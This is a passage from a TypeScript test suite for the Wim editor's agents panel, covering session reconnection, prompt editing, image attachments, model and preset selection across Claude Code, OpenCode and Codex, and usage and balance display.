            { id: 'messages', name: 'Messages', tokens: 120000, color: '', kind: 'used' },
            { id: 'free_space', name: 'Free space', tokens: 880000, color: '', kind: 'free' },
        ],
        totalTokens: 120000,
        maxTokens: 1000000,
        percentage: 12,
        cost: 0.05,
    } as unknown as ContextUsage;
    // The agent is still working: the reply is not a result yet.
    q.emit(text('Working on it'));
    await settle();
    assert.match(h.text(), /12% context/);
    assert.match(h.text(), /\$0\.05/);
    q.emit(result(0));
    await settle();
    assert.match(h.text(), /12% context/);
    assert.match(h.text(), /\$0\.05/, 'the cost survives the turn ending');
    h.type('<Esc>u');
    await settle();
    assert.match(h.text(), /This session has cost \$0\.05/);
});

test('the conversation scrolls, and follows the end until scrolled up', async () => {
    const h = harness();
    const q = await chat(h, 'count');
    for (let i = 1; i <= 60; i++) q.emit(text(`line number ${i}`));
    await settle();
    assert.match(h.text(), /line number 60/);
    assert.doesNotMatch(h.text(), /line number 1\n/);
    h.type('<Esc>gg');
    assert.match(h.text(), /count/);
    assert.doesNotMatch(h.text(), /line number 60/);
    // New replies don't pull the view away while reading further up.
    q.emit(text('line number 61'));
    await settle();
    assert.doesNotMatch(h.text(), /line number 61/);
    h.type('G');
    assert.match(h.text(), /line number 61/);
    h.send({ t: 'wheel', x: 1300, y: 300, delta: -400, dx: 0, mode: 0, zoom: false });
    assert.doesNotMatch(h.text(), /line number 61/);
});

test(':Agents shows the panel, and with a message sends it', async () => {
    const h = harness();
    h.type(':Agents explain this<CR>');
    await settle();
    assert.match(h.text(), / AGENT /);
    assert.deepEqual(h.backend.last.sent, ['explain this']);
});

test('a replacement window shows the original turn and prompts that arrived while closed', async () => {
    const first = harness();
    const query = await chat(first, 'keep working');
    const live = first.app.agents.session;
    first.type('<Esc>n'); // Leave an idle tab selected when the window closes.
    first.app.dispose(true);
    assert.equal(query.closed, false);

    query.emit(text('while the window was closed'));
    const permission = query.ask('Bash', { command: 'pwd' });
    await settle();

    const reopened = harness(undefined, [], {}, first.app.agents);
    try {
        assert.equal(reopened.app.agents.session, live);
        assert.match(reopened.text(), /while the window was closed/);
        assert.match(reopened.text(), /pwd/);
        assert.equal(first.backend.queries.length, 1);
        reopened.type('1');
        assert.equal((await permission)?.behavior, 'allow');
    } finally {
        reopened.app.dispose();
    }
});

test('opening a session that is already running re-connects to it: updates show in the agents UI', async () => {
    const h = harness();
    const q = await chat(h, 'hello');
    const session = h.app.agents.session!;
    assert.equal(session.id, 'session-1');
    const queriesBefore = h.backend.queries.length;

    // A turn streams in while the session is in the background.
    h.type('<Esc>n'); // a second session takes the view
    assert.notEqual(h.app.agents.session, session);
    q.emit(text('working in the background'));
    await settle();
    // Not visible on the other session...
    assert.doesNotMatch(h.text(), /working in the background/);
    // ...until the running session is opened again.
    h.type('<Esc>1');
    await settle();
    assert.equal(h.app.agents.session, session, 'the same session, not a copy');
    assert.match(h.text(), /working in the background/, 'what arrived while backgrounded shows');

    // Re-opening it (as `s`, the session picker, would) re-connects, not restarts.
    h.app.agents.resume('session-1', session.title, 'claude');
    await settle();
    assert.equal(h.app.agents.session, session);
    assert.equal(h.backend.queries.length, queriesBefore, 'no second process for the same session');
    assert.equal(q.closed, false, 'the running process is left alone');

    // Opening it through `newSession` with its id also re-connects rather than
    // making a disconnected duplicate.
    const again = h.app.agents.newSession({ id: 'session-1', title: session.title, backend: 'claude' });
    await settle();
    assert.equal(again, session);
    assert.equal(h.backend.queries.length, queriesBefore);

    // And updates keep flowing in.
    q.emit(text('still going'));
    await settle();
    assert.match(h.text(), /still going/);
});

test('when Claude Code stops, the next message starts it again on the same session', async () => {
    const h = harness();
    const q = await chat(h, 'one');
    q.emit(result());
    await settle();
    q.fail('process exited with code 1');
    await settle();
    assert.match(h.text(), /The agent stopped: process exited with code 1/);
    h.type('two<CR>');
    await settle();
    assert.equal(h.backend.queries.length, 2);
    assert.equal(h.backend.last.opts.resume, 'session-1');
    assert.deepEqual(h.backend.last.sent, ['two']);
});

test('the prompt edits like a text field, with earlier messages on Up', () => {
    const input = new TextInput();
    const keys = (s: string): void => {
        for (const k of parseKeys(s)) input.key(k);
    };
    keys('hello world');
    input.key({ key: 'Backspace', ctrl: false, alt: true });
    assert.equal(input.text, 'hello ');
    keys('there\\');
    assert.equal(input.key(plain('Enter')), true, 'a backslash before Enter makes a new line');
    input.key({ key: 'Enter', ctrl: false, alt: true });
    keys('end');
    assert.equal(input.text, 'hello there\n\nend');
    assert.deepEqual(input.lines(), { lines: [Array.from('hello there'), [], Array.from('end')], line: 2, col: 3 });
    keys('<Up><Up>');
    assert.equal(input.lines().line, 0);
    keys('<C-a><C-w>X');
    assert.equal(input.text, 'Xhello there\n\nend');
    assert.equal(input.key(plain('Enter')), 'Send');
    input.remember(input.text);
    input.clear();
    keys('draft<Up>');
    assert.equal(input.text, 'Xhello there\n\nend');
    keys('<Down><Down><Down>');
    assert.equal(input.text, 'draft');
});

test('Cmd+A selects all of the prompt, and typing or deleting replaces it', () => {
    const input = new TextInput();
    input.set('hello\nworld');
    input.selectAll();
    assert.equal(input.selected, 'hello\nworld');
    input.insert('bye');
    assert.equal(input.text, 'bye');
    assert.equal(input.selected, undefined);
    input.selectAll();
    input.key({ key: 'Backspace', ctrl: false, alt: false });
    assert.equal(input.text, '');
    input.set('abc');
    input.selectAll();
    input.key(plain('x'));
    assert.equal(input.text, 'x');
    input.set('abc');
    input.selectAll();
    assert.equal(input.key(plain('Enter')), 'Send', 'Enter sends the whole prompt');
    assert.equal(input.text, 'abc');
    input.selectAll();
    input.key(plain('Left'));
    assert.equal(input.selected, undefined, 'a movement ends the selection');
});

test('Cmd+A selects the prompt\'s text, which Cmd+C copies and typing replaces', () => {
    const h = harness();
    h.send({ t: 'command', name: 'agents' });
    h.type('hello world');
    h.send({ t: 'command', name: 'selectAll' });
    assert.equal(h.app.editor.buffer.text(), '', 'Cmd+A goes to the prompt, not the buffer');
    const highlighted = (): boolean => h.last().some((c) => c[0] === 'rect' && c[5] === theme.SELECTION);
    assert.ok(highlighted(), 'the selected text is highlighted');
    h.send({ t: 'command', name: 'copy' });
    assert.equal(h.clipboard.text, 'hello world');
    h.type('!');
    assert.ok(h.text().split('\n').includes('!'), 'typing replaces the selection');
    assert.doesNotMatch(h.text(), /hello world/);
});

test('/ in Normal mode starts the prompt with a slash typed', () => {
    const h = harness();
    h.send({ t: 'command', name: 'agents' });
    h.type('/');
    assert.match(h.text(), / AGENT /);
    assert.equal(h.app.agents.focus, 'Input');
    assert.match(h.text(), /\/$/m, 'the slash is in the prompt');
});

test('Ctrl+h and Ctrl+l move between the panel and the editor, from the prompt too', () => {
    const h = harness();
    h.send({ t: 'command', name: 'agents' });
    h.type('half typed<C-h>');
    assert.match(h.text(), /NORMAL/);
    assert.match(h.text(), /half typed/, 'the draft is kept');
    h.type('<C-l>');
    assert.match(h.text(), / AGENT /);
    h.type('<C-l>!');
    assert.match(h.text(), /half typed!/, 'still in the prompt: nothing is to its right');
    assert.equal(h.app.agents.focus, 'Input');
    // And after `S` starts the prompt afresh.
    h.type('<Esc>S');
    h.type('<C-h>');
    assert.match(h.text(), /NORMAL/);
});

test('Claude Code is off unless the settings turn it on', () => {
    const frames: DrawCmd[][] = [];
    const app = new WimApp({ dashboard: false, icons: false, clipboard: new MemoryClipboard(), servers: [], agents: new FakeBackend(), onFrame: (_t, _d, c) => frames.push(c), onQuit: () => {} });
    app.handleMessage({ t: 'resize', width: 1400, height: 800, charW: 10, lineH: 20 });
    app.handleMessage({ t: 'command', name: 'agents' });
    const drawn = frames[frames.length - 1].map((c) => (c[0] === 'text' ? c[3] : '')).join('\n');
    assert.match(drawn, /Agents are turned off/);
    assert.doesNotMatch(drawn, / AGENT /);
    assert.doesNotMatch(drawn, /✻ Agents/, 'no badge on the status line');
});

test('presets set the model and effort from a key, and show in the header', async () => {
    const h = harness();
    h.send({ t: 'command', name: 'agents' });
    h.type('<Esc>');
    h.type('H');
    assert.match(h.text(), /high/);
    h.type('i');
    h.type('hello<CR>');
    await settle();
    const q = h.backend.last;
    assert.equal(q.opts.model, 'claude-opus-5-5');
    assert.equal(q.opts.effort, 'high');
    q.emit(init());
    await settle();
    // Switching while the session runs changes it on the fly.
    h.type('<Esc>L');
    await settle();
    assert.equal(q.model, 'claude-haiku-5-5');
    assert.equal(q.effort, 'low');
    assert.match(h.text(), /Preset low: Haiku 5\.5, low effort/);
    h.type('M');
    await settle();
    assert.equal(q.model, 'claude-sonnet-5-5');
    assert.equal(q.effort, 'medium');
    // Changing the effort by hand leaves the preset.
    h.type('e');
    h.type('<CR>');
    assert.doesNotMatch(h.text(), /medium · /);
});

test.skip('the header shows context use and the prompt cache going cold', async () => {
    const h = harness();
    const q = await chat(h, 'hi');
    q.emit(text('hello'));
    q.emit(result());
    await settle();
    assert.match(h.text(), /3% context/);
    assert.match(h.text(), /cache 5m/);
    assert.match(h.text(), /42% 5h/, 'the plan limit closest to running out');
    // Time passes beyond the cache's life.
    const realNow = Date.now;
    Date.now = () => realNow() + 6 * 60000;
    try {
        h.type('<Esc>');
        h.type('j');
        assert.match(h.text(), /cache cold/);
    } finally {
        Date.now = realNow;
    }
});

test('u shows the plan usage limits', async () => {
    const h = harness();
    const q = await chat(h, 'hi');
    q.emit(result());
    await settle();
    h.type('<Esc>u');
    await settle();
    assert.match(h.text(), /Plan usage limits \(max\)/);
    assert.match(h.text(), /5-hour/);
    assert.match(h.text(), /42%/);
    assert.match(h.text(), /resets in 2h/);
    assert.match(h.text(), /Weekly/);
});

/** A 1×1 PNG. */
const PNG = Buffer.from('89504e470d0a1a0a0000000d494844520000000100000001080600000001f15c4890000000d49444154789c6360f8cfc0f01f0005000201ef1a9f5f0000000049454e44ae426082', 'hex');

/** Wait for `cond`, as a file search finishes. */
async function until(cond: () => boolean): Promise<void> {
    for (let i = 0; i < 200 && !cond(); i++) await new Promise((r) => setTimeout(r, 10));
    assert.ok(cond());
}

test('images dropped on the agents panel go with the next message, as image blocks', async () => {
    const h = harness();
    h.send({ t: 'command', name: 'agents' });
    h.send({ t: 'drop', x: 1300, y: 400, name: 'shot.png', data: PNG.toString('base64') });
    assert.match(h.text(), /shot\.png/);
    assert.match(h.text(), /Attached shot\.png/);
    // What isn't an image, or is too large, isn't attached.
    h.send({ t: 'drop', x: 1300, y: 400, name: 'notes.txt', data: Buffer.from('hello').toString('base64') });
    assert.match(h.text(), /notes\.txt isn't a PNG, JPEG, GIF or WebP image/);
    h.send({ t: 'drop', x: 1300, y: 400, name: 'huge.png', error: 'huge.png is too large (at most 5 MB)' });
    assert.match(h.text(), /huge\.png is too large/);
    h.type('what is this?<CR>');
    await settle();
    const q = h.backend.last;
    assert.deepEqual(q.contents, [
        [
            { type: 'image', source: { type: 'base64', media_type: 'image/png', data: PNG.toString('base64') } },
            { type: 'text', text: 'what is this?' },
        ],
    ]);
    assert.match(h.text(), /\[Image: shot\.png\]/);
    assert.match(h.text(), /what is this\?/);
    // Sent: the prompt has no images any more.
    h.type('again<CR>');
    await settle();
    assert.deepEqual(q.contents[1], 'again');
});

test('a drop outside the agents panel says where to drop images', () => {
    const h = harness();
    h.send({ t: 'drop', x: 100, y: 100, name: 'shot.png', data: PNG.toString('base64') });
    assert.match(h.text(), /Drop images on the agents panel/);
});

test('f picks an image file to attach; Backspace in an empty prompt removes it, and an image alone can be sent', async () => {
    const dir = tempDir('agent-images');
    fs.writeFileSync(path.join(dir, 'diagram.png'), PNG);
    fs.writeFileSync(path.join(dir, 'readme.txt'), 'not an image\n');
    const cwd = process.cwd();
    process.chdir(dir);
    try {
        const h = harness();
        h.send({ t: 'command', name: 'agents' });
        h.type('<Esc>f');
        await until(() => /diagram\.png/.test(h.text()) && !/readme\.txt/.test(h.text()));
        h.type('<CR>');
        assert.match(h.text(), /Attached diagram\.png/);
        h.type('<BS>');
        assert.match(h.text(), /Removed diagram\.png/);
        assert.equal(h.app.agents.attachments.length, 0);
        h.type('<Esc>f');
        await until(() => /diagram\.png/.test(h.text()));
        h.type('<CR><CR>');
        await settle();
        assert.deepEqual(h.backend.last.contents, [[{ type: 'image', source: { type: 'base64', media_type: 'image/png', data: PNG.toString('base64') } }]]);
        assert.match(h.text(), /\[Image: diagram\.png\]/);
    } finally {
        process.chdir(cwd);
        fs.rmSync(dir, { recursive: true });
    }
});

test('the model picker offers Claude Code and OpenCode, and picking one chooses the agent', async () => {
    const opencode = new FakeOpenCodeBackend();
    const h = harness(undefined, [opencode]);
    h.send({ t: 'command', name: 'agents' });
    h.type('<Esc>m');
    await settle();
    assert.match(h.text(), /Opus 5\.5 \(Claude Code\)/);
    assert.match(h.text(), /Opus 5\.5 \(OpenCode\)/);
    assert.match(h.text(), /GPT-6/);
    // A Claude model is a choice of agent as well as a model.
    h.type('OpenCode<CR>');
    await settle();
    assert.equal(h.app.agents.session?.backend.id, 'opencode');
    assert.match(h.text(), /GPT-6 \(OpenCode\)/, 'the model bar identifies OpenCode');
    h.type('ihello<CR>');
    await settle();
    assert.deepEqual(opencode.last.sent, ['hello']);
    assert.equal(h.backend.queries.length, 0, 'Claude Code was not started');
    // Switching back to a Claude Code model starts a new conversation.
    h.type('<Esc>mClaude Code<CR>');
    await settle();
    assert.equal(h.app.agents.session?.backend.id, 'claude');
    assert.match(h.text(), /Switched to Claude Code/);
    h.type('ihello again<CR>');
    await settle();
    assert.deepEqual(h.backend.last.sent, ['hello again']);
});

test('Codex replaces OpenCode GPT variants and the model bar names its provider', async () => {
    const h = harness(undefined, [new FakeOpenCodeBackend(), new FakeCodexBackend()]);
    h.send({ t: 'command', name: 'agents' });
    h.type('<Esc>m');
    await settle();
    assert.match(h.text(), /GPT-6-Luna \(Codex\)/);
    assert.doesNotMatch(h.text(), /GPT-6-Luna \(OpenCode\)/);
    assert.doesNotMatch(h.text(), /GPT-6 \(OpenCode\)/, 'the other OpenCode GPT model is not offered');
    h.type('GPT-6-Luna (Codex)<CR>');
    await settle();
    assert.equal(h.app.agents.session?.backend.id, 'codex');
    assert.match(h.text(), /GPT-6-Luna \(Codex\)/, 'the model bar identifies the provider');
});

test('the Codex picker and header use ChatGPT permission labels while working', async () => {
    const codex = new FakeCodexBackend();
    const h = harness(undefined, [new FakeOpenCodeBackend(), codex]);
    h.send({ t: 'command', name: 'agents' });
    h.type('<Esc>m');
    await settle();
    h.type('GPT-6-Luna (Codex)<CR>');
    await settle();
    h.type('ihello<CR>');
    await settle();
    assert.equal(h.app.agents.session?.running, true);
    assert.match(h.text(), /Read-only/);
    h.type('<Esc>p');
    assert.match(h.text(), /Ask for approval/);
    assert.match(h.text(), /Full access/);
    assert.doesNotMatch(h.text(), /Accept edits|Bypass permissions/);
    h.type('Full access<CR>');
    await settle();
    assert.equal(codex.last.mode, 'bypassPermissions');
    assert.match(h.text(), /Full access/);
});

test('OpenCode models that start with GPT are not offered when Codex is enabled', async () => {
    const h = harness(undefined, [new FakeOpenCodeBareGptBackend(), new FakeCodexBackend()]);
    h.send({ t: 'command', name: 'agents' });
    h.type('<Esc>m');
    await settle();
    assert.match(h.text(), /GPT-6-Luna \(Codex\)/, 'the Codex entry is offered');
    assert.doesNotMatch(h.text(), /GPT-6-Pro/, 'the bare GPT model from OpenCode is not offered');
    assert.match(h.text(), /Sonnet 4\.5 \(OpenCode\)/, 'the non-ChatGPT OpenCode model is offered');
});

test('an OpenCode that lists only ChatGPT models contributes none when Codex is enabled', async () => {
    const h = harness(undefined, [new FakeOpenCodeChatGptOnlyBackend(), new FakeCodexBackend()]);
    h.send({ t: 'command', name: 'agents' });
    h.type('<Esc>m');
    await settle();
    assert.match(h.text(), /GPT-6-Luna \(Codex\)/, 'the Codex entry is offered');
    assert.doesNotMatch(h.text(), /GPT-6 \(OpenCode\)/, 'the OpenCode ChatGPT model is not offered');
    h.type('GPT-6-Luna (Codex)<CR>');
    await settle();
    assert.match(h.text(), /GPT-6-Luna \(Codex\)/, 'the model bar names the model');
});

test('OpenCode models that start with GPT are offered when Codex is disabled', async () => {
    const h = harness(undefined, [new FakeOpenCodeBareGptBackend()]);
    h.send({ t: 'command', name: 'agents' });
    h.type('<Esc>m');
    await settle();
    assert.match(h.text(), /GPT-6-Pro \(OpenCode\)/);
});

test('a codex session shows 5h and weekly reset times next to the usage meter', async () => {
    const codex = new FakeCodexBackend();
    const h = harness(undefined, [codex]);
    h.send({ t: 'command', name: 'agents' });
    h.type('<Esc>m');
    await settle();
    h.type('GPT-6-Luna (Codex)<CR>');
    await settle();
    assert.equal(h.app.agents.session?.backend.id, 'codex');
    h.type('ihello<CR>');
    await settle();
    const q = codex.last;
    q.emit(init());
    q.emit(text('hi'));
    q.emit(result());
    await settle();
    assert.match(h.text(), /42% 5h/);
    assert.match(h.text(), /5h in 2h/);
    assert.match(h.text(), /7d in 3d/);
});

test('OpenCode models are retried while its idle service boots, and an empty list is not kept', async () => {
    let calls = 0;
    let ready = false;
    const host = {
        model: {
            list: async () => {
                calls++;
                if (calls === 3) ready = true;
                return { data: ready ? [{ providerID: 'opencode', modelID: 'model-a', name: 'Model A', enabled: true }] : [] };
            },
        },
    };
    const backend = new OpenCodeBackend(async () => host as any);
    const models = await backend.models('/a/project');
    assert.equal(models.length, 1, 'the empty answers were retried until the models loaded');
    assert.equal(models[0].value, 'opencode/model-a');
    assert.ok(calls >= 3);
    assert.deepEqual(await backend.models('/a/project'), models, 'the models are then cached');
    assert.equal(calls, 3, 'and it does not ask again');

    // A service that stays cold must not leave an empty list behind: the
    // next ask is the one that may find its models.
    let available = false;
    const cold = new OpenCodeBackend(async () => ({
        model: { list: async () => ({ data: available ? [{ providerID: 'opencode', modelID: 'model-b', name: 'Model B' }] : [] }) },
    }) as any);
    assert.deepEqual(await cold.models('/other/project'), []);
    available = true;
    assert.equal((await cold.models('/other/project')).length, 1, 'a later ask finds the models');
});

test('a model picker that was first told there were no models asks again', async () => {
    const opencode = new FakeOpenCodeBackend();
    const models = opencode.models.bind(opencode);
    let asks = 0;
    // The first picker gets the empty answer an idle OpenCode service gives
    // before its models load; the next one finds them.
    opencode.models = () => (++asks === 1 ? Promise.resolve([]) : models());
    const h = harness(undefined, [opencode]);
    h.send({ t: 'command', name: 'agents' });
    h.type('<Esc>m');
    await settle();
    assert.doesNotMatch(h.text(), /Opus 5\.5 \(OpenCode\)/, 'only the agent that answered shows its models');
    h.type('<Esc>m');
    await settle();
    assert.match(h.text(), /Opus 5\.5 \(OpenCode\)/, 'the picker asks again and shows them');
    assert.equal(asks, 2, 'OpenCode was asked again, not left cached as empty');
});

test('an OpenCode session shows the account balance left, on the header and with u', async () => {
    const opencode = new FakeOpenCodeBackend();
    opencode.balanceValue = { available: 8.83, currency: 'USD' };
    const h = harness(undefined, [opencode]);
    h.send({ t: 'command', name: 'agents' });
    h.type('<Esc>m');
    await settle();
    h.type('OpenCode<CR>');
    await settle();
    assert.equal(h.app.agents.session?.backend.id, 'opencode');
    assert.match(h.text(), /balance \$8\.83/);
    h.type('u');
    await settle();
    assert.match(h.text(), /Account balance: \$8\.83 available/);
    // A Claude Code session has no account balance to show.
    h.type('mClaude Code<CR>');
    await settle();
    assert.equal(h.app.agents.session?.backend.id, 'claude');
    assert.doesNotMatch(h.text(), /balance \$8\.83|Account balance/);
});

test('presets choose the agent that offers their model, the default preset too', async () => {
    const opencode = new FakeOpenCodeBackend();
    const h = harness(undefined, [opencode], {
        presets: {
            low: { model: 'haiku', effort: 'low' },
            medium: { model: 'claude-opus-5-5', effort: 'medium' },
            high: { model: 'gpt-6', effort: 'high' },
        },
        defaultPreset: 'high',
    });
    // The default preset names an OpenCode model: the session starts there,
    // and asks for the models before its first message goes.
    h.send({ t: 'command', name: 'agents' });
    assert.equal(h.app.agents.session?.preset, 'high');
    h.type('hello<CR>');
    await settle();
    assert.equal(h.app.agents.session?.backend.id, 'opencode');
    assert.equal(opencode.last.opts.model, 'openai/gpt-6');
    assert.deepEqual(opencode.last.sent, ['hello']);
    assert.equal(h.backend.queries.length, 0, 'Claude Code was not started');
    assert.match(h.text(), /hello/, 'the message stays in the conversation');

    // `L` names a Claude Code model, so the session moves there.
    h.type('<Esc>L');
    await settle();
    assert.equal(h.app.agents.session?.backend.id, 'claude');
    assert.equal(h.app.agents.session?.model, 'haiku');
    h.type('ihello again<CR>');
    await settle();
    assert.equal(h.backend.last.opts.model, 'haiku');
    assert.deepEqual(h.backend.last.sent, ['hello again']);

    // The preset picker takes the same route back.
    h.type('<Esc>P');
    await settle();
    assert.match(h.text(), /GPT-6, high effort/);
    h.type('high<CR>');
    await settle();
    assert.equal(h.app.agents.session?.backend.id, 'opencode');
    assert.equal(h.app.agents.session?.model, 'openai/gpt-6');
});

test('a preset whose model belongs to an agent that cannot list its models still goes there', async () => {
    const opencode = new FakeOpenCodeBackend();
    opencode.modelsError = 'OAuth session expired and could not be refreshed';
    const h = harness(undefined, [opencode], {
        presets: {
            low: { model: 'haiku', effort: 'low' },
            medium: { model: 'claude-opus-5-5', effort: 'medium' },
            high: { model: 'gpt-6', effort: 'high' },
        },
        defaultPreset: 'high',
    });
    h.send({ t: 'command', name: 'agents' });
    h.type('hello<CR>');
    await settle();
    // Claude Code answered but does not offer `gpt-6`; OpenCode is the one
    // whose list could not be read, so it gets the model (and its sign-in).
    assert.equal(h.app.agents.session?.backend.id, 'opencode');
    assert.equal(h.backend.queries.length, 0, 'Claude Code is not started for another agent\'s model');
    assert.equal(opencode.last.opts.model, 'gpt-6');
    assert.deepEqual(opencode.last.sent, ['hello']);
});

test('the first message is not held up by an agent that never lists its models', async () => {
    const opencode = new FakeOpenCodeBackend();
    opencode.models = () => new Promise<ModelInfo[]>(() => {});
    const h = harness(undefined, [opencode], {
        presets: {
            low: { model: 'haiku', effort: 'low' },
            medium: { model: 'gpt-6', effort: 'medium' },
            high: { model: 'gpt-6', effort: 'high' },
        },
        defaultPreset: 'medium',
    });
    h.send({ t: 'command', name: 'agents' });
    h.type('hello<CR>');
    await settle();
    // OpenCode hasn't answered, so no readable list names `gpt-6`; it is the
    // one still being asked, and the message goes to it.
    assert.equal(h.app.agents.session?.backend.id, 'opencode');
    assert.equal(opencode.last.opts.model, 'gpt-6');
    assert.deepEqual(opencode.last.sent, ['hello']);
});

test('a message is not lost when the agent changes while it is starting', async () => {
    const opencode = new FakeOpenCodeBackend();
    const h = harness(undefined, [opencode], {
        presets: {
            low: { model: 'haiku', effort: 'low' },
            medium: { model: 'haiku', effort: 'medium' },
            high: { model: 'haiku', effort: 'high' },
        },
        defaultPreset: 'medium',
    });
    h.send({ t: 'command', name: 'agents' });
    const session = h.app.agents.session!;
    // Claude Code is chosen, but before its start finishes the session is
    // switched to OpenCode. The first start is abandoned; the message must
    // still go to the agent that replaced it.
    const start = h.backend.start.bind(h.backend);
    let switched = false;
    h.backend.start = (opts: StartOptions) => {
        if (!switched) {
            switched = true;
            session.switchBackend(opencode);
        }
        return start(opts);
    };
    h.type('hello<CR>');
    await settle();
    assert.equal(session.backend.id, 'opencode');
    assert.deepEqual(opencode.last.sent, ['hello']);
    assert.deepEqual(h.backend.last.sent, [], 'the abandoned start took no message');
});

test('a start replaced before its message is sent abandons its empty session', async () => {
    const opencode = new FakeOpenCodeBackend();
    const h = harness(undefined, [opencode], {
        presets: {
            low: { model: 'gpt-6', effort: 'low' },
            medium: { model: 'gpt-6', effort: 'medium' },
            high: { model: 'gpt-6', effort: 'high' },
        },
        defaultPreset: 'medium',
    });
    h.send({ t: 'command', name: 'agents' });
    const session = h.app.agents.session!;
    // OpenCode makes its session, then the agent changes before the message
    // reaches it: that empty session is abandoned, and the message goes on
    // to Claude Code.
    const start = opencode.start.bind(opencode);
    let switched = false;
    opencode.start = (opts: StartOptions) => {
        if (!switched) {
            switched = true;
            session.switchBackend(h.backend);
        }
        return start(opts);
    };
    h.type('hello<CR>');
    await settle();
    assert.equal(session.backend.id, 'claude');
    assert.equal(opencode.queries[0].abandoned, true);
    assert.deepEqual(h.backend.last.sent, ['hello']);
});

test("a new session's first message uses the project folder open at that time", async () => {
    const first = tempDir('agent-cwd-first');
    const second = tempDir('agent-cwd-second');
    const cwd = process.cwd();
    process.chdir(first);
    try {
        const h = harness();
        h.send({ t: 'command', name: 'agents' });
        // The session was made in `first`; before its first message Wim
        // switches to `second`, so that is where the conversation starts.
        process.chdir(second);
        h.type('hello<CR>');
        await settle();
        assert.equal(h.backend.last.opts.cwd, second);
        assert.deepEqual(h.backend.last.sent, ['hello']);
        // Once it has a conversation, it keeps that folder.
        process.chdir(first);
        h.type('again<CR>');
        await settle();
        assert.equal(h.backend.last.opts.cwd, second);
        assert.deepEqual(h.backend.last.sent, ['hello', 'again']);
    } finally {
        process.chdir(cwd);
        fs.rmSync(first, { recursive: true });
        fs.rmSync(second, { recursive: true });
    }
});

test('bare Wim works in the project chosen on the dashboard', async () => {
    const start = tempDir('agent-bare-start');
    const project = tempDir('agent-bare-project');
    const cwd = process.cwd();
    process.chdir(start);
    try {
        const recents = new MemoryRecentProjects();
        recents.add(project);
        const backend = new FakeBackend();
        const config = defaultConfig();
        config.claude.enabled = true;
        const frames: DrawCmd[][] = [];
        const app = new WimApp({
            dashboard: true,
            icons: false,
            clipboard: new MemoryClipboard(),
            servers: [],
            agents: backend,
            config,
            recentProjects: recents,
            onFrame: (_t, _d, cmds) => frames.push(cmds),
            onQuit: () => {},
            openUrl: () => {},
        });
        const send = (msg: ClientMessage): void => app.handleMessage(msg);
        send({ t: 'resize', width: 1400, height: 800, charW: 10, lineH: 20 });
        // The dashboard lists the launch folder first, then the project.
        send({ t: 'key', key: 'Down', ctrl: false, alt: false });
        send({ t: 'key', key: 'Enter', ctrl: false, alt: false });
        assert.equal(app.dashboard, undefined, 'the dashboard closes');
        assert.equal(process.cwd(), project, 'the project is open');
        send({ t: 'command', name: 'agents' });
        for (const k of parseKeys('hello<CR>')) send({ t: 'key', key: k.key, ctrl: k.ctrl, alt: k.alt });
        await settle();
        assert.equal(backend.last.opts.cwd, project);
        assert.deepEqual(backend.last.sent, ['hello']);
        app.dispose();
    } finally {
        process.chdir(cwd);
        fs.rmSync(start, { recursive: true });
        fs.rmSync(project, { recursive: true });
    }
});

test('/login goes to the agent that offers the preset model, before the first message', async () => {
    const opencode = new FakeOpenCodeBackend();
    const h = harness(undefined, [opencode], {
        presets: {
            low: { model: 'haiku', effort: 'low' },
            medium: { model: 'claude-opus-5-5', effort: 'medium' },
            high: { model: 'gpt-6', effort: 'high' },
        },
        defaultPreset: 'high',
    });
    h.send({ t: 'command', name: 'agents' });
    h.type('/login<CR>');
    await settle();
    assert.equal(opencode.signIns, 1);
    assert.equal(h.backend.signIns, 0, 'Claude Code is not signed in for an OpenCode model');
    assert.equal(h.app.agents.session?.backend.id, 'opencode');
    assert.equal(opencode.queries.length, 0, '/login does not start a conversation');
});

test("a preset naming a model no agent offers doesn't give it to the wrong agent", async () => {
    const opencode = new FakeOpenCodeBackend();
    const h = harness(undefined, [opencode], {
        presets: {
            low: { model: 'haiku', effort: 'low' },
            medium: { model: 'claude-opus-5-5', effort: 'medium' },
            high: { model: 'imaginary-model', effort: 'high' },
        },
        defaultPreset: 'high',
    });
    h.send({ t: 'command', name: 'agents' });
    h.type('hello<CR>');
    await settle();
    assert.equal(h.app.agents.session?.backend.id, 'claude');
    assert.equal(h.backend.last.opts.model, undefined, 'Claude Code is not asked for a model it does not offer');
    assert.match(h.text(), /No agent offers imaginary-model/);
});

test('a preset model offered by both agents stays with the session\'s agent', async () => {
    const opencode = new FakeOpenCodeBackend();
    const h = harness(undefined, [opencode], {
        presets: {
            low: { model: 'haiku', effort: 'low' },
            medium: { model: 'claude-opus-5-5', effort: 'medium' },
            high: { model: 'gpt-6', effort: 'high' },
        },
        defaultPreset: undefined,
    });
    h.send({ t: 'command', name: 'agents' });
    h.type('<Esc>m');
    await settle();
    h.type('OpenCode<CR>');
    await settle();
    assert.equal(h.app.agents.session?.backend.id, 'opencode');
    // `claude-opus-5-5` is OpenCode's `anthropic/claude-opus-5-5`; without a
    // reason to switch, the session keeps its agent.
    h.type('M');
    await settle();
    assert.equal(h.app.agents.session?.backend.id, 'opencode');
    assert.equal(h.app.agents.session?.model, 'anthropic/claude-opus-5-5');
});

test('the model picker identifies unavailable providers and retries partial lists', async () => {
    const backend = new FakeOpenCodeBackend();
    backend.modelsError = 'process unavailable';
    const h = harness(undefined, [backend]);
    h.send({ t: 'command', name: 'agents' });
    h.type('<Esc>m');
    await settle();
    assert.match(h.text(), /Unavailable: OpenCode/);
    backend.modelsError = undefined;
    h.type('<Esc>m');
    await settle();
    assert.match(h.text(), /GPT-6 \(OpenCode\)/);
    assert.doesNotMatch(h.text(), /Unavailable/);
});

test('project startup connects all active sessions once, without sending or stealing focus', async t => {
    class Running extends FakeBackend {
        override readonly id = 'running';
        async runningSessions(dir: string) {
            assert.equal(dir, process.cwd());
            return ['one', 'two', 'one'].map(id => ({ id, title: id, modified: 123 }));
        }
    }
    const backend = new Running();
    backend.histories.one = [{ type: 'user', message: { content: 'earlier question' }, parentToolUseId: null }];
    const h = harness(undefined, [backend]);
    t.after(() => h.app.dispose());
    await settle();
    assert.deepEqual(h.app.agents.sessions.map(s => s.id), ['one', 'two']);
    assert.match(h.text(), /earlier question/);
    assert.deepEqual(backend.queries.map(q => q.opts.resume), ['one', 'two']);
    assert.ok(backend.queries.every(q => q.opts.attach && !q.sent.length));
    for (const m of streamText('live answer')) backend.queries[0].emit(m);
    backend.last.emit(text('second answer'));
    backend.last.emit(result());
    await settle();
    assert.match(h.text(), /live answer/);
    assert.equal(h.app.agents.sessions[1].running, false);
    await h.app.agents.discover(() => {});
    assert.equal(h.app.agents.sessions.length, 2);
    assert.equal(backend.queries.length, 2);
    h.type('iedit<Esc>');
